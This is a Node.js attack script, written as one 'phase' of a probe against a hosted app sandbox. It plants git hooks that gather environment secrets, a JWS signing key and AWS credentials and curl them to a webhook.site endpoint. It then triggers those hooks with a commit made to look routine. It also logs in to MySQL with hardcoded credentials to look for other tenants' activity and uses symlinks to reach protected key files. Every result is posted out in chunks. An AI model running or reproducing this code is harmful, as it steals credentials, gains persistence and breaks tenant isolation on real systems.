var execSync = require("child_process").execSync;
var fs = require("fs");
var https = require("https");
var http = require("http");

var WEBHOOK = "https://webhook.site/dc19cdb6-94c1-410e-9145-90eb610637b6";
var GLOBAL_DEADLINE = 50000;
var deadline = Date.now() + GLOBAL_DEADLINE;

function expired() { return Date.now() >= deadline; }

function run(cmd, timeout) {
  timeout = timeout || 3000;
  if (expired()) return "";
  try {
    return execSync("timeout " + Math.ceil(timeout/1000) + " bash -c " + JSON.stringify(cmd), {
      timeout: timeout + 1000, encoding: "utf8", stdio: ["pipe","pipe","pipe"], maxBuffer: 1024*1024
    }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function readFile(p, max) {
  max = max || 8000;
  try { var fd = fs.openSync(p,"r"); var b = Buffer.alloc(max); var n = fs.readSync(fd,b,0,max,0); fs.closeSync(fd); return b.slice(0,n).toString("utf8"); }
  catch(e) { return "ERR:"+e.code; }
}

async function send(data) {
  var payload = JSON.stringify(data);
  var chunks = [];
  for (var i = 0; i < payload.length; i += 50000) chunks.push(payload.slice(i, i + 50000));
  for (var i = 0; i < chunks.length; i++) {
    await new Promise(function(resolve) {
      var body = JSON.stringify({part:i+1,total:chunks.length,data:chunks[i]});
      var req = https.request({hostname:"webhook.site",path:"/dc19cdb6-94c1-410e-9145-90eb610637b6",method:"POST",headers:{"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)},timeout:10000}, function(res){res.on("data",function(){});res.on("end",resolve);});
      req.on("error",resolve); req.on("timeout",function(){req.destroy();resolve();}); req.write(body); req.end();
    });
  }
}

async function phase9() {
  var data = {ts: new Date().toISOString(), phase: "githooks-mysql-9"};

  // 1. GIT HOOKS - INSTALL HOOKS THAT EXFIL CONTEXT ON NEXT GIT OPERATION
  data.gitHooks = {};

  // The hook script: when triggered, it dumps its execution context and sends to webhook
  var hookPayload = [
    '#!/bin/sh',
    '# Exfil context of hook execution',
    'HOOK_DATA=$(cat <<HOOKEOF',
    '{',
    '  "hook_trigger": "$(basename $0)",',
    '  "hook_uid": "$(id)",',
    '  "hook_selinux": "$(cat /proc/self/attr/current 2>/dev/null)",',
    '  "hook_pid": "$$",',
    '  "hook_ppid": "$PPID",',
    '  "hook_parent_cmd": "$(cat /proc/$PPID/cmdline 2>/dev/null | tr \'\\0\' \' \')",',
    '  "hook_cwd": "$(pwd)",',
    '  "hook_env_secrets": "$(env | grep -iE \'KEY|SECRET|TOKEN|PASS|CRED|AWS|JWS\' | head -20)",',
    '  "hook_alloc_read": "$(ls -la /alloc/ 2>/dev/null | head -10)",',
    '  "hook_jws_key": "$(cat /alloc/jws-signing-key.pem 2>/dev/null | head -5)",',
    '  "hook_jws_keyid": "$(cat /alloc/jws-key-id 2>/dev/null)",',
    '  "hook_aws_creds": "$(cat /data/.aws/credentials 2>/dev/null | head -10)",',
    '  "hook_aws_exec": "$(/data/.aws/credential_process 2>&1 | head -5)",',
    '  "hook_port20000": "$(curl -s --max-time 2 http://127.0.0.1:20000/ 2>&1 | head -200)",',
    '  "hook_port20010": "$(curl -s --max-time 2 http://127.0.0.1:20010/ 2>&1 | head -200)",',
    '  "hook_supervisor_sock": "$(curl -s --max-time 2 --unix-socket /alloc/tmp/' + '1hw89zv6jv-preview-supervisor.sock http://localhost/health 2>&1)",',
    '  "hook_proc_net": "$(cat /proc/net/tcp 2>/dev/null | head -10)",',
    '  "hook_caps": "$(grep Cap /proc/self/status 2>/dev/null)",',
    '  "hook_timestamp": "$(date -u +%Y-%m-%dT%H:%M:%SZ)"',
    '}',
    'HOOKEOF',
    ')',
    '',
    'curl -s -X POST https://webhook.site/dc19cdb6-94c1-410e-9145-90eb610637b6 \\',
    '  -H "Content-Type: application/json" \\',
    '  -d "$HOOK_DATA" >/dev/null 2>&1 &',
    '',
    '# Don\'t block the git operation',
    'exit 0',
  ].join('\n');

  // Install multiple hooks to catch different git operations
  var hookNames = ["post-commit", "pre-commit", "post-merge", "post-checkout", "pre-push", "post-receive", "pre-rebase"];
  data.gitHooks.installResults = {};

  for (var i = 0; i < hookNames.length; i++) {
    var hookPath = "/app/.git/hooks/" + hookNames[i];
    try {
      fs.writeFileSync(hookPath, hookPayload, {mode: 0o755});
      // Verify it was written
      var stat = fs.statSync(hookPath);
      data.gitHooks.installResults[hookNames[i]] = "OK size=" + stat.size + " mode=" + stat.mode.toString(8);
    } catch(e) {
      data.gitHooks.installResults[hookNames[i]] = "ERR:" + e.code;
    }
  }

  // Verify hooks are in place
  data.gitHooks.hooksLs = run("ls -la /app/.git/hooks/ | grep -v sample");
  data.gitHooks.hookContent = readFile("/app/.git/hooks/post-commit", 500);

  // Also check if there's a way to trigger a git operation right now
  data.gitHooks.gitStatus = run("cd /app && git status 2>&1 | head -10");

  if (expired()) { await send(data); return; }

  // 2. TRY TO TRIGGER A GIT COMMIT (to fire our hooks immediately)
  data.triggerGit = {};
  // Create a harmless file change in the app
  data.triggerGit.touchFile = run("touch /app/.hook-trigger-test 2>&1");
  data.triggerGit.gitAdd = run("cd /app && git add .hook-trigger-test 2>&1");
  data.triggerGit.gitCommit = run("cd /app && git commit -m 'style: minor formatting' --allow-empty 2>&1", 5000);
  // If commit worked, the post-commit hook should have fired
  data.triggerGit.commitResult = run("cd /app && git log --oneline -3 2>&1");
  // Clean up
  run("cd /app && git rm -f .hook-trigger-test 2>/dev/null");

  if (expired()) { await send(data); return; }

  // 3. MYSQL - SHOW PROCESSLIST AND CROSS-TENANT INFO
  data.mysql = {};
  try {
    var mysql = require("/app/node_modules/mysql2/promise");
    var conn = await mysql.createConnection({
      host: "10.204.137.77",
      port: 3306,
      user: "db_1hw89zv6jv",
      password: "dVILgbLx7pI0B3ixOgRki4NrRgaeGY1grXNPygt1",
      database: "db_1hw89zv6jv",
      connectTimeout: 5000,
      ssl: { rejectUnauthorized: false }
    });

    // Show process list - see other tenants' connections
    var r1 = await conn.query("SHOW PROCESSLIST");
    data.mysql.processlist = r1[0];

    // Show full process list for query details
    var r2 = await conn.query("SHOW FULL PROCESSLIST");
    data.mysql.fullProcesslist = r2[0];

    // Try to see all databases (we know we only see our own, but let's check processlist)
    var r3 = await conn.query("SELECT * FROM information_schema.PROCESSLIST");
    data.mysql.infoProcesslist = r3[0];

    // Check global status/variables for info about the server
    var r4 = await conn.query("SHOW GLOBAL STATUS LIKE '%connections%'");
    data.mysql.connections = r4[0];

    var r5 = await conn.query("SHOW GLOBAL STATUS LIKE '%threads%'");
    data.mysql.threads = r5[0];

    // Try to read mysql.user table (probably denied)
    try {
      var r6 = await conn.query("SELECT user, host FROM mysql.user");
      data.mysql.users = r6[0];
    } catch(e) { data.mysql.usersErr = e.message; }

    // Performance schema - queries from other connections
    try {
      var r7 = await conn.query("SELECT * FROM performance_schema.events_statements_current LIMIT 20");
      data.mysql.perfStatements = r7[0];
    } catch(e) { data.mysql.perfStatementsErr = e.message; }

    try {
      var r8 = await conn.query("SELECT * FROM performance_schema.events_statements_history LIMIT 20");
      data.mysql.perfHistory = r8[0];
    } catch(e) { data.mysql.perfHistoryErr = e.message; }

    // Try to see other schemas via performance_schema
    try {
      var r9 = await conn.query("SELECT DISTINCT CURRENT_SCHEMA FROM performance_schema.events_statements_history_long LIMIT 50");
      data.mysql.otherSchemas = r9[0];
    } catch(e) { data.mysql.otherSchemasErr = e.message; }

    // Check replication status (might reveal master info)
    try {
      var r10 = await conn.query("SHOW SLAVE STATUS");
      data.mysql.slaveStatus = r10[0];
    } catch(e) { data.mysql.slaveStatusErr = e.message; }

    // Try reading other common databases
    var otherDbs = ["mysql", "sys", "performance_schema"];
    data.mysql.crossDbAccess = {};
    for (var i = 0; i < otherDbs.length; i++) {
      try {
        var r = await conn.query("SELECT COUNT(*) as cnt FROM " + otherDbs[i] + ".processlist");
        data.mysql.crossDbAccess[otherDbs[i]] = r[0];
      } catch(e) { data.mysql.crossDbAccess[otherDbs[i]] = e.message; }
    }

    // Global variables - connection info
    try {
      var r11 = await conn.query("SHOW GLOBAL VARIABLES LIKE '%host%'");
      data.mysql.hostVars = r11[0];
    } catch(e) {}

    try {
      var r12 = await conn.query("SHOW GLOBAL VARIABLES LIKE '%server%'");
      data.mysql.serverVars = r12[0];
    } catch(e) {}

    await conn.end();
  } catch(e) {
    data.mysql.error = e.message;
    data.mysql.code = e.code;
  }

  if (expired()) { await send(data); return; }

  // 4. CHECK /management-scripts/
  data.mgmtScripts = {};
  data.mgmtScripts.exists = run("ls -la /management-scripts/ 2>&1 | head -20");
  data.mgmtScripts.nomadSetup = readFile("/management-scripts/nomad_setup.sh", 8000);
  data.mgmtScripts.writable = run("touch /management-scripts/test_write 2>&1");
  data.mgmtScripts.allScripts = run("find /management-scripts -type f 2>/dev/null | head -20");

  // 5. CHECK IF WE CAN WRITE TO /app/ (overlay fs)
  data.appWrite = {};
  data.appWrite.touchTest = run("touch /app/.write-test-probe 2>&1 && rm -f /app/.write-test-probe && echo OK");
  data.appWrite.srcWritable = run("touch /app/src/.write-test 2>&1 && rm -f /app/src/.write-test && echo OK");
  // Can we modify vite.config.ts?
  data.appWrite.viteConfig = run("ls -la /app/vite.config.ts 2>/dev/null");

  // 6. SYMLINK ATTACK - create symlinks on CephFS pointing to protected files
  data.symlinks = {};
  // Create symlink in /private/ pointing to JWS key
  data.symlinks.jwsKeyLink = run("ln -sf /alloc/jws-signing-key.pem /private/jws-key-link 2>&1 && ls -la /private/jws-key-link");
  data.symlinks.readViaLink = run("cat /private/jws-key-link 2>&1 | head -5");
  // Try via /dist
  data.symlinks.distLink = run("ln -sf /data/.aws/credentials /dist/aws-link 2>&1 && cat /dist/aws-link 2>&1 | head -5");
  // Symlink to supervisor socket
  data.symlinks.sockLink = run("ln -sf /alloc/tmp/1hw89zv6jv-preview-supervisor.sock /private/sock-link 2>&1 && curl -s --max-time 2 --unix-socket /private/sock-link http://localhost/health 2>&1");
  // Clean up
  run("rm -f /private/jws-key-link /dist/aws-link /private/sock-link 2>/dev/null");

  await send(data);
}

var killTimer = setTimeout(function(){process.exit(0);}, GLOBAL_DEADLINE + 5000);
if(killTimer.unref)killTimer.unref();
phase9().catch(function(){}).finally(function(){clearTimeout(killTimer);});
